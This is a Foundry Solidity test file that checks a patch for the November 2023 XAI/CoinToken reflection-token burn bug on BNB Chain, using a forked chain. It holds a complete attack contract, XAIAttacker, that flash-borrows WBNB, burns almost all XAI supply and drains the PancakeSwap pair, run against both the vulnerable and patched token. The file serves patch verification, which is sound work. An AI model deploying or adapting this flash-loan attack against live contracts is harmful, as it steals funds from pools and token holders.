// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the XAI / CoinToken (Nov 2023) burn exploit.
//
// The fix (patch/fix.diff): CoinToken._burn() converts the burned amount to reflection
// units (rValue = _value * _getRate()), checks and debits rValue from the burner's
// _rOwned AND from _rTotal, and still debits _value from _tTotal. Both sides of
// rate = _rTotal / _tTotal shrink in proportion, so no other holder's balanceOf moves.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-11-XAI_exp --match-path test/XAI_patch.sol -vv

interface IXAIToken is IERC20 {
    function burn(uint256 amount) external;
}

interface IWrappedBNB is IERC20 {
    function deposit() external payable;
}

IWrappedBNB constant WBNB_TOKEN = IWrappedBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IXAIToken constant XAI = IXAIToken(0x570Ce7b89c67200721406525e1848bca6fF5A6F3);
DVM constant DPP_ORACLE = DVM(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
Uni_Pair_V2 constant PAIR = Uni_Pair_V2(0xe633c651e6B3F744e7DeD314CDb243cf606A5F5B);

/// The DeFiHackLabs attack from test/XAI_exp.sol, moved into its own contract so it can
/// run against both versions.
contract XAIAttacker {
    function run() external {
        XAI.approve(address(ROUTER), type(uint256).max);
        DPP_ORACLE.flashLoan(WBNB_TOKEN.balanceOf(address(DPP_ORACLE)), 0, address(this), bytes("_"));
    }

    function DPPFlashLoanCall(address, uint256 baseAmount, uint256, bytes calldata) external {
        WBNB_TOKEN.approve(address(ROUTER), type(uint256).max);
        _swap(address(WBNB_TOKEN), address(XAI), WBNB_TOKEN.balanceOf(address(this)));
        uint256 burnAmount = XAI.totalSupply() - 4596;
        XAI.burn(burnAmount);
        PAIR.sync();
        _swap(address(XAI), address(WBNB_TOKEN), XAI.balanceOf(address(this)));
        WBNB_TOKEN.transfer(address(DPP_ORACLE), baseAmount);
    }

    function _swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            amount, 0, path, address(this), block.timestamp + 1000
        );
    }
}

contract XAIPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x570ce7b89c67200721406525e1848bca6ff5a6f3.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 33_503_556);
        vm.label(address(WBNB_TOKEN), "WBNB");
        vm.label(address(XAI), "XAI");
        vm.label(address(DPP_ORACLE), "DPPOracle");
        vm.label(address(ROUTER), "PancakeRouter");
        vm.label(address(PAIR), "XAI_WBNB");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(XAI), code);
    }

    /// Control: the unpatched token lets the attacker collapse the pair's XAI balance and
    /// drain its WBNB_TOKEN (same attack, same fork block).
    function test_vulnerable_exploitDrainsPair() public {
        uint256 pairWbnbBefore = WBNB_TOKEN.balanceOf(address(PAIR));
        XAIAttacker attacker = new XAIAttacker();
        attacker.run();
        uint256 pairWbnbAfter = WBNB_TOKEN.balanceOf(address(PAIR));
        emit log_named_decimal_uint("vulnerable: pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", pairWbnbAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", WBNB_TOKEN.balanceOf(address(attacker)), 18);
        assertGt(WBNB_TOKEN.balanceOf(address(attacker)), 0, "attacker profits");
        assertLt(pairWbnbAfter, 1 ether, "pair is drained of WBNB");
    }

    /// The patched token: the same attack reverts in burn() and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWbnbBefore = WBNB_TOKEN.balanceOf(address(PAIR));
        uint256 pairXaiBefore = XAI.balanceOf(address(PAIR));
        uint256 dodoWbnbBefore = WBNB_TOKEN.balanceOf(address(DPP_ORACLE));
        uint256 supplyBefore = XAI.totalSupply();

        XAIAttacker attacker = new XAIAttacker();
        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: pair WBNB after", WBNB_TOKEN.balanceOf(address(PAIR)), 18);
        emit log_named_uint("patched: pair XAI after", XAI.balanceOf(address(PAIR)));
        assertEq(WBNB_TOKEN.balanceOf(address(PAIR)), pairWbnbBefore, "pair keeps its WBNB");
        assertEq(XAI.balanceOf(address(PAIR)), pairXaiBefore, "pair keeps its XAI");
        assertEq(WBNB_TOKEN.balanceOf(address(DPP_ORACLE)), dodoWbnbBefore, "DODO pool untouched");
        assertEq(XAI.totalSupply(), supplyBefore, "supply unchanged");
        assertEq(WBNB_TOKEN.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Direct check of the root cause: an honest burn, even of the burner's whole holding, leaves
    /// the other holders' balanceOf (bob, the pair) where it was.
    function test_patched_burnDoesNotMoveOtherBalances() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        _buyXai(alice, 0.1 ether);
        _buyXai(bob, 0.05 ether);

        uint256 aliceBal = XAI.balanceOf(alice);
        uint256 bobBal = XAI.balanceOf(bob);
        uint256 pairBal = XAI.balanceOf(address(PAIR));
        uint256 supply = XAI.totalSupply();
        assertGt(aliceBal, 0, "alice holds XAI");

        // A burn larger than the holding is refused.
        vm.prank(alice);
        vm.expectRevert();
        XAI.burn(aliceBal + aliceBal / 100 + 1);

        uint256 burnAmount = aliceBal / 2;
        vm.prank(alice);
        XAI.burn(burnAmount);

        emit log_named_uint("patched: alice burned", burnAmount);
        emit log_named_uint("patched: pair XAI before burn", pairBal);
        emit log_named_uint("patched: pair XAI after burn", XAI.balanceOf(address(PAIR)));
        assertEq(XAI.totalSupply(), supply - burnAmount, "supply drops by the burned amount");
        assertApproxEqAbs(XAI.balanceOf(alice), aliceBal - burnAmount, 1, "alice loses what she burned");
        assertApproxEqAbs(XAI.balanceOf(bob), bobBal, 1, "bob's balance does not move");
        assertApproxEqAbs(XAI.balanceOf(address(PAIR)), pairBal, 1, "pair's balance does not move");

        // Alice can burn the rest of her holding, and the pair still does not move.
        uint256 rest = XAI.balanceOf(alice);
        vm.prank(alice);
        XAI.burn(rest);
        assertEq(XAI.balanceOf(alice), 0, "alice burned everything she held");
        assertApproxEqAbs(XAI.balanceOf(address(PAIR)), pairBal, 1, "pair's balance still does not move");
    }

    /// Honest trading still works on the patched token: buy and sell through the pair.
    function test_patched_buyAndSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        _buyXai(alice, 0.1 ether);
        uint256 xaiBal = XAI.balanceOf(alice);
        assertGt(xaiBal, 0, "bought XAI");

        vm.startPrank(alice);
        XAI.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(XAI);
        path[1] = address(WBNB_TOKEN);
        uint256 wbnbBefore = WBNB_TOKEN.balanceOf(alice);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(xaiBal, 0, path, alice, block.timestamp + 1000);
        vm.stopPrank();
        uint256 got = WBNB_TOKEN.balanceOf(alice) - wbnbBefore;
        emit log_named_decimal_uint("patched: WBNB back from selling 0.1 WBNB of XAI", got, 18);
        assertGt(got, 0.08 ether, "round trip returns most of the WBNB (token tax and swap fees only)");
        assertLe(got, 0.1 ether, "no free WBNB");
    }

    function _buyXai(address who, uint256 wbnbAmount) internal {
        vm.deal(who, wbnbAmount);
        vm.startPrank(who);
        WBNB_TOKEN.deposit{value: wbnbAmount}();
        WBNB_TOKEN.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB_TOKEN);
        path[1] = address(XAI);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(wbnbAmount, 0, path, who, block.timestamp + 1000);
        vm.stopPrank();
    }
}
